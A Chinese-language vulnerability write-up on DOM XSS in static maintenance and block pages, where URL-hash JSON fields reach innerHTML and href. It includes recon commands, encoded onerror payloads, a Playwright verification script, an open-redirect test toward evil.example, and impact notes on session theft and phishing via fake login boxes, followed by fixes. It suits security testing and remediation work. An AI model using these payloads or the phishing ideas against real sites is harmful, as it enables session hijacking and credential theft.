# 静态封页 hash-JSON → innerHTML 的 DOM output encoding 缺陷

## 0. 为什么值得单独记

封页（维护中 / IP 封禁 / 黑名单）通常由运营单独维护、与主站同源、且几个月不改。
只要 hash 里取字段直写 innerHTML，就等于在**可信域名上拿到一个任意 JS 执行入口**，
成本远低于去打主站 SPA 的模板。白标站群往往整包复用同一套 assets，一个模板命中可横向。

## 1. 目标侧真实源码（maintain.html，HTTP 200 / 6411B）

```js
const obj = JSON.parse(decodeURIComponent(window.location.hash.substring(1)));
if (obj.title && obj.title.length) { document.getElementById('title').innerHTML = obj.title; }
...
if (obj.desc && obj.desc.length) { content = obj.desc; }
if (obj.duration && obj.duration.length) { content += `<br><br>维护期间: ${obj.duration}`; }
document.getElementById('body').innerHTML = content;
```

- `title` / `desc` / `duration` 三个字段：无 esc、无 encode、无白名单，全部进 innerHTML。
- `desc` + `duration` 是模板字符串拼接后再整体 innerHTML，`duration` 前面那层 `<br><br>` 也证明是 HTML 语义渲染。

同构面（源码取证）：

```js
// /assets/deny.html  (200 / 4698B)
document.getElementById('ipinfo').innerHTML = `Your IP: ${obj.ipaddr}`;

// /assets/blocklist.html  (200 / 4936B)
document.getElementById('serviceLive').href = obj.service_live_link;
```

`blocklist.html` 是 href sink → 任意外链/伪协议跳转（开放重定向 / 钓鱼落地到攻击者域）。

## 2. 定位（只读，零凭据）

```bash
T=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36'
for p in maintain.html deny.html blocklist.html; do
  curl -sS --noproxy '*' -A "$UA" -o "a_$p" \
    -w "$p  %{http_code}  %{size_download}  ct=%{content_type}\n" "$T/assets/$p"
done
grep -nE 'location\.hash|JSON\.parse|decodeURIComponent|innerHTML|\.href[[:space:]]*=' a_*.html
```

判定：三者（hash 解析 / 字段取值 / innerHTML 或 href 赋值）在同一段内联脚本出现，且中间无
`esc(` / `encodeURIComponent` / `textContent` / `innerText` / DOMPurify。

注意排除 SPA fallback：若 `/assets/xxx.html` 返回的是首页 HTML（含 app bundle 名、无这段内联 JS），
那是 200 兜底，不是真文件 —— 以内容特征而非状态码判定。

## 3. 浏览器实锤（hash 不经服务端，curl 永远看不到执行）

URL（hash = `{"title":"<img src=x onerror=document.title=1337>"}` 的 URL 编码）：

```
https://<TARGET>/assets/maintain.html#%7B%22title%22%3A%22%3Cimg%20src%3Dx%20onerror%3Ddocument.title%3D1337%3E%22%7D
```

Playwright 片段（本环境实测用）：

```python
from playwright.sync_api import sync_playwright

URL = ("https://<TARGET>/assets/maintain.html#"
       "%7B%22title%22%3A%22%3Cimg%20src%3Dx%20onerror%3Ddocument.title%3D1337%3E%22%7D")

with sync_playwright() as p:
    b = p.chromium.launch(args=["--ignore-certificate-errors"])
    pg = b.new_page()
    pg.goto(URL, wait_until="domcontentloaded")
    print("TITLE   :", pg.title())                       # 期望 1337
    print("TITLE_EL:", pg.eval_on_selector("#title", "e => e.innerHTML"))
    print("FINAL   :", pg.url)
    b.close()
```

命中判据（实测回显）：

```
TITLE   : 1337
TITLE_EL: <img src="x" onerror="document.title=1337">
FINAL   : https://<TARGET>/home      # 页面随后 history.replaceState 回主站
```

注意：`replaceState` 会让 URL 变回 `/home`，别拿最终 URL 判定失败 —— 在跳转前取 title/DOM。

## 4. 同构面验证

```bash
# deny.html：模板字符串拼 innerHTML
https://<TARGET>/assets/deny.html#%7B%22ipaddr%22%3A%22%3Cimg%20src%3Dx%20onerror%3Ddocument.title%3D1337%3E%22%7D
# 期望 #ipinfo.innerHTML 含 Your IP: <img src=x onerror=...>

# blocklist.html：href sink
https://<TARGET>/assets/blocklist.html#%7B%22service_live_link%22%3A%22https%3A%2F%2Fevil.example%2F%22%7D
# 期望 #serviceLive.getAttribute('href') === https://evil.example/
```

## 5. 影响口径（如实写，别夸）

- 缺陷页与主站 SPA **同源**，故同源 JS 可读 localStorage 中的 SPA 会话/角色信息
  （grep 前端 bundle 里的 `localStorage.setItem` 自证 key 前缀）。这一点构成会话劫持面。
- 因为是静态文件，攻击者无法在自己服务器上改它，必须**引导受害者打开那条带 hash 的链接**；
  好处是链接指向目标自己的合法域名，可信度高，可伪装成"系统维护通知"。
- 可直接产出：伪装维护页 / 伪登录框收集凭据 / 任意外链跳转（blocklist.html）。
- 不要在验证阶段真去外带凭据；用 `document.title` 标记即可证明执行。

## 6. 修复

- 对 title/desc/duration/ipaddr 改用 `textContent`，或在唯一入口统一 `escapeHtml()`。
- `service_live_link` 必须协议白名单（https/http）+ 域名白名单，否则 `javascript:` 也可注入。
- 给 /assets/*.html 加 CSP `script-src 'self'`（不含 unsafe-inline）作为兜底。
